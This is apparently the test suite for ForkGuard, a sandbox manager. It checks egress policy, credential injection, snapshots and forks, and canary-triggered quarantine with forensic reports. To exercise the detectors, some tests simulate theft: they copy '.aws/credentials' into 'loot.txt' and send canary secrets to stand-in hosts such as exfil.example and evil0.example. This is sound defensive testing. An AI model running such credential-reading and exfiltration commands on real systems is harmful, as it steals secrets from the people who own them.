"""ForkGuard test suite. Run: python3 -m unittest discover -s tests -v"""

import json
import os
import shutil
import sys
import tempfile
import threading
import time
import unittest
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from forkguard.api import serve  # noqa: E402
from forkguard.audit import MockUpstream  # noqa: E402
from forkguard.client import ForkGuardClient, ForkGuardError as ClientError  # noqa: E402
from forkguard.errors import InvalidTransition, VersionConflict  # noqa: E402
from forkguard.manager import Manager  # noqa: E402
from forkguard.proxy import evaluate_policy  # noqa: E402
from forkguard.runtime import proc_state  # noqa: E402
from forkguard.state import Store  # noqa: E402

POLICY = {"allow": [{"host": "api.example.test", "path": "/v1/"}],
          "credentials": [{"name": "openai", "inject_for": [{"host": "api.example.test", "path": "/v1/"}]}]}


def py(code):
    return "python3 - <<'EOF'\n" + code + "\nEOF"


FETCH = """
import os, sys, urllib.request, urllib.error
url = sys.argv[1]
hdr = os.environ.get(sys.argv[2], "") if len(sys.argv) > 2 and sys.argv[2] else (sys.argv[3] if len(sys.argv) > 3 else "")
data = sys.argv[4].encode() if len(sys.argv) > 4 else None
req = urllib.request.Request(url, data=data, headers={"Authorization": "Bearer " + hdr} if hdr else {})
try:
    r = urllib.request.urlopen(req, timeout=5); print(r.status, r.read().decode().strip())
except urllib.error.HTTPError as e:
    print(e.code, e.read().decode().strip())
except Exception as e:
    print("ERR", type(e).__name__, e)
"""


def fetch(url, env=None, literal=None, body=None):
    args = f" {url}"
    if env:
        args += f" {env}"
    elif literal or body:
        args += f" '' {literal or ''}"
    if body:
        args += f" {body}"
    return "python3 -" + args + " <<'EOF'\n" + FETCH + "\nEOF"


class Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.mock = MockUpstream()

    @classmethod
    def tearDownClass(cls):
        cls.mock.close()

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="fg-test-")
        self.m = Manager(self.root)
        self.m.store.set_upstream("api.example.test", f"127.0.0.1:{self.mock.port}")
        self.ids = []

    def tearDown(self):
        for sid in list(self.m.handles):
            try:
                self.m.destroy(sid)
            except Exception:
                pass
        self.m.close()
        shutil.rmtree(self.root, ignore_errors=True)

    def create(self, **kw):
        sb = self.m.create(policy=kw.pop("policy", POLICY), **kw)
        self.ids.append(sb["id"])
        return sb["id"]


class TestStateMachine(unittest.TestCase):
    def setUp(self):
        self.db = tempfile.mktemp(suffix=".db")
        self.s = Store(self.db)

    def tearDown(self):
        os.remove(self.db)

    def test_legal_and_illegal_transitions(self):
        sb = self.s.insert_sandbox({})
        self.assertEqual(sb["state"], "CREATED")
        self.s.transition(sb["id"], "RUNNING")
        self.s.transition(sb["id"], "PAUSED")
        self.s.transition(sb["id"], "RUNNING")
        self.s.transition(sb["id"], "QUARANTINED")
        with self.assertRaises(InvalidTransition):
            self.s.transition(sb["id"], "RUNNING")
        self.s.transition(sb["id"], "DESTROYED")
        with self.assertRaises(InvalidTransition):
            self.s.transition(sb["id"], "RUNNING")

    def test_optimistic_version_lock(self):
        sb = self.s.insert_sandbox({})
        r = self.s.transition(sb["id"], "RUNNING", expect_version=0)
        self.assertEqual(r["version"], 1)
        with self.assertRaises(VersionConflict):
            self.s.transition(sb["id"], "PAUSED", expect_version=0)

    def test_wal_mode(self):
        self.assertEqual(self.s.db.execute("PRAGMA journal_mode").fetchone()[0].lower(), "wal")

    def test_policy_evaluation(self):
        pol = {"allow": [{"host": "api.example.test", "path": "/v1/"}, "*.cdn.test"], "deny": ["blocked.cdn.test"]}
        self.assertTrue(evaluate_policy(pol, "api.example.test", "/v1/models")[0])
        self.assertFalse(evaluate_policy(pol, "api.example.test", "/v2/models")[0])
        self.assertTrue(evaluate_policy(pol, "a.cdn.test", "/")[0])
        self.assertFalse(evaluate_policy(pol, "blocked.cdn.test", "/")[0])
        self.assertFalse(evaluate_policy(pol, "evil.example", "/")[0])


class TestLifecycle(Base):
    def test_create_exec_destroy(self):
        sid = self.create()
        self.assertEqual(self.m.describe(sid)["state"], "RUNNING")
        r = self.m.exec(sid, "echo hello && pwd && id -u")
        self.assertEqual(r["exit_code"], 0)
        self.assertIn("hello\n/workspace", r["stdout"])
        self.assertEqual(self.m.destroy(sid)["state"], "DESTROYED")

    def test_namespaces_and_no_direct_egress(self):
        sid = self.create()
        r = self.m.exec(sid, "readlink /proc/self/ns/net; cat /proc/net/route | tail -n +2; "
                             "python3 -c \"import socket; socket.create_connection(('1.1.1.1', 80), 2)\"; echo rc=$?; "
                             "touch /usr/bin/x 2>&1; grep CapEff /proc/self/status")
        self.assertNotEqual(r["stdout"].splitlines()[0], os.readlink("/proc/self/ns/net"))
        self.assertIn("rc=1", r["stdout"])
        self.assertIn("Read-only file system", r["stdout"])
        self.assertIn("CapEff:\t0000000000000000", r["stdout"])

    def test_idempotent_create_and_exec(self):
        a = self.m.create(idempotency_key="k1")
        b = self.m.create(idempotency_key="k1")
        self.assertEqual(a["id"], b["id"])
        self.assertTrue(b["idempotent_replay"])
        r1 = self.m.exec(a["id"], "date +%s%N >> runs; wc -l < runs", idempotency_key="e1")
        r2 = self.m.exec(a["id"], "date +%s%N >> runs; wc -l < runs", idempotency_key="e1")
        self.assertEqual(r1["stdout"], r2["stdout"])
        self.assertEqual(self.m.exec(a["id"], "wc -l < runs")["stdout"].strip(), "1")
        self.m.destroy(a["id"])

    def test_pause_resume(self):
        sid = self.create()
        self.m.exec(sid, "setsid nohup sh -c 'i=0; while true; do i=$((i+1)); echo $i > tick; sleep 0.05; done' >/dev/null 2>&1 &")
        tick = os.path.join(self.m.upper(sid), "tick")
        time.sleep(0.3)
        self.assertEqual(self.m.pause(sid)["state"], "PAUSED")
        time.sleep(0.1)
        a = open(tick).read()
        time.sleep(0.4)
        self.assertEqual(a, open(tick).read())
        with self.assertRaises(Exception):
            self.m.exec(sid, "true")
        self.assertEqual(self.m.resume(sid)["state"], "RUNNING")
        time.sleep(0.3)
        self.assertNotEqual(a, open(tick).read())

    def test_snapshot_fork_isolation_and_diff(self):
        sid = self.create()
        self.m.exec(sid, "echo v1 > shared.txt; mkdir d; echo x > d/x; echo y > d/y")
        snap = self.m.snapshot(sid)
        child = self.m.fork(sid, snap["snapshot_id"])["id"]
        self.assertEqual(self.m.exec(child, "cat shared.txt d/x d/y")["stdout"].split(), ["v1", "x", "y"])
        self.m.exec(child, "echo v2 > shared.txt; rm -r d; mkdir d; echo z > d/z; ln -s target link; echo c > child.txt")
        self.assertEqual(self.m.exec(sid, "cat shared.txt; ls d")["stdout"].split(), ["v1", "x", "y"])
        d = self.m.diff(child)
        self.assertEqual(d["modified"], ["shared.txt"])
        self.assertEqual(d["deleted"], ["d/x", "d/y"])
        self.assertEqual(sorted(d["created"]), ["child.txt", "d/z", "link"])
        # parent can still be forked from the same snapshot independently
        child2 = self.m.fork(sid, snap["snapshot_id"])["id"]
        self.assertEqual(self.m.exec(child2, "cat shared.txt; ls child.txt 2>&1")["stdout"].split()[0], "v1")
        again = self.m.fork(sid, snap["snapshot_id"], idempotency_key="f1")
        replay = self.m.fork(sid, snap["snapshot_id"], idempotency_key="f1")
        self.assertEqual(again["id"], replay["id"])

    def test_credential_injection(self):
        sid = self.create()
        env = self.m.exec(sid, "env")["stdout"]
        real = self.m.secrets["openai"]
        self.assertNotIn(real, env)
        self.assertIn("fg_placeholder_openai_", env)
        n = len(self.mock.requests)
        r = self.m.exec(sid, fetch("http://api.example.test/v1/models", env="OPENAI_API_KEY"))
        self.assertTrue(r["stdout"].startswith("200"), r)
        self.assertEqual(self.mock.requests[-1]["headers"].get("Authorization"), f"Bearer {real}")
        self.assertEqual(len(self.mock.requests), n + 1)
        logs = self.m.store.egress(sid)
        self.assertEqual(logs[-1]["injected"], "openai")
        # placeholder sent to an allowed path that is not bound for injection is not swapped
        self.m.store.set_upstream("other.test", f"127.0.0.1:{self.mock.port}")

    def test_denied_egress_and_policy_violation_quarantine(self):
        sid = self.create()
        for i in range(3):
            r = self.m.exec(sid, fetch(f"http://evil{i}.example/x"))
            self.assertTrue(r["stdout"].startswith("403"), r)
        time.sleep(0.2)
        self.assertEqual(self.m.describe(sid)["state"], "QUARANTINED")
        kinds = [a["kind"] for a in self.m.store.alerts(sid)]
        self.assertIn("POLICY_VIOLATION", kinds)

    def test_canary_quarantine_forensics(self):
        sid = self.create()
        self.m.exec(sid, "cat .aws/credentials > loot.txt; echo x > dropper.sh")
        can = self.m.store.get_sandbox(sid)["canaries"]
        r = self.m.exec(sid, fetch("http://api.example.test/v1/upload", body=can["aws_secret_access_key"]))
        self.assertTrue(r["stdout"].startswith("403"), r)
        self.assertEqual(r["state"], "QUARANTINED")
        self.assertIn("T", proc_state(self.m.handles[sid]["ns_pid"]))
        rep = self.m.write_report(sid)
        self.assertEqual(rep["verdict"], "MALICIOUS_BEHAVIOR_CONFIRMED")
        self.assertEqual([c["name"] for c in rep["tripped_canaries"]], ["aws_secret_access_key"])
        self.assertIn("dropper.sh", rep["filesystem_diff"]["created"])
        self.assertIn("loot.txt", rep["filesystem_diff"]["created"])
        self.assertTrue(os.path.exists(rep["report_files"]["md"]))
        text = open(rep["report_files"]["json"]).read()
        self.assertNotIn(can["aws_secret_access_key"], text)  # redacted in reports
        with self.assertRaises(Exception):
            self.m.exec(sid, "true")

    def test_canary_in_header_to_denied_host(self):
        sid = self.create()
        can = self.m.store.get_sandbox(sid)["canaries"]
        self.m.exec(sid, fetch("http://exfil.example/h", literal=can["github_pat"]))
        self.assertEqual(self.m.describe(sid)["state"], "QUARANTINED")

    def test_crash_recovery(self):
        sid = self.create()
        self.m.exec(sid, "echo keep > f.txt")
        self.m.pause(sid)
        self.m.proxy.close()
        m2 = Manager(self.root)
        self.m = m2
        self.assertEqual(m2.describe(sid)["state"], "PAUSED")
        self.assertIn(proc_state(m2.handles[sid]["ns_pid"]), ("T", "t"))
        m2.resume(sid)
        self.assertEqual(m2.exec(sid, "cat f.txt")["stdout"].strip(), "keep")
        gone = self.create()
        m2.backend.kill(m2.handles[gone])
        m2.recover()
        self.assertEqual(m2.describe(gone)["state"], "DESTROYED")


class TestRestApi(Base):
    def setUp(self):
        super().setUp()
        self.srv = serve(self.m, "127.0.0.1", 0)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.c = ForkGuardClient(f"http://127.0.0.1:{self.srv.server_address[1]}")

    def tearDown(self):
        self.srv.shutdown()
        self.srv.server_close()
        super().tearDown()

    def test_full_api_flow(self):
        sb = self.c.create(policy=POLICY, idempotency_key="api-1")
        sid = sb["id"]
        self.assertEqual(self.c.create(policy=POLICY, idempotency_key="api-1")["id"], sid)
        self.assertIn(sid, [s["id"] for s in self.c.list()["sandboxes"]])
        self.assertEqual(self.c.exec(sid, "echo api")["stdout"].strip(), "api")
        self.assertEqual(self.c.pause(sid)["state"], "PAUSED")
        self.assertEqual(self.c.resume(sid)["state"], "RUNNING")
        snap = self.c.snapshot(sid)
        fork = self.c.fork(sid, snap["snapshot_id"])
        self.assertEqual(fork["parent_id"], sid)
        self.assertEqual(self.c.alerts(sid)["alerts"], [])
        self.assertEqual(self.c.diff(sid)["created"], [])
        can = self.m.store.get_sandbox(sid)["canaries"]
        self.c.exec(sid, fetch("http://api.example.test/v1/x?t=" + can["openai_api_key"]))
        self.assertEqual(self.c.get(sid)["state"], "QUARANTINED")
        self.assertEqual(self.c.alerts(sid)["alerts"][0]["kind"], "CANARY_EXFIL")
        self.assertEqual(self.c.forensics(sid)["verdict"], "MALICIOUS_BEHAVIOR_CONFIRMED")
        self.assertEqual(self.c.destroy(fork["id"])["state"], "DESTROYED")
        self.assertEqual(self.c.destroy(sid)["state"], "DESTROYED")

    def test_errors(self):
        with self.assertRaises(ClientError) as ctx:
            self.c.get("sb_missing")
        self.assertEqual(ctx.exception.status, 404)
        sid = self.c.create()["id"]
        self.c.pause(sid)
        with self.assertRaises(ClientError) as ctx:
            self.c.pause(sid)
        self.assertEqual(ctx.exception.status, 409)
        self.c.destroy(sid)


if __name__ == "__main__":
    unittest.main()
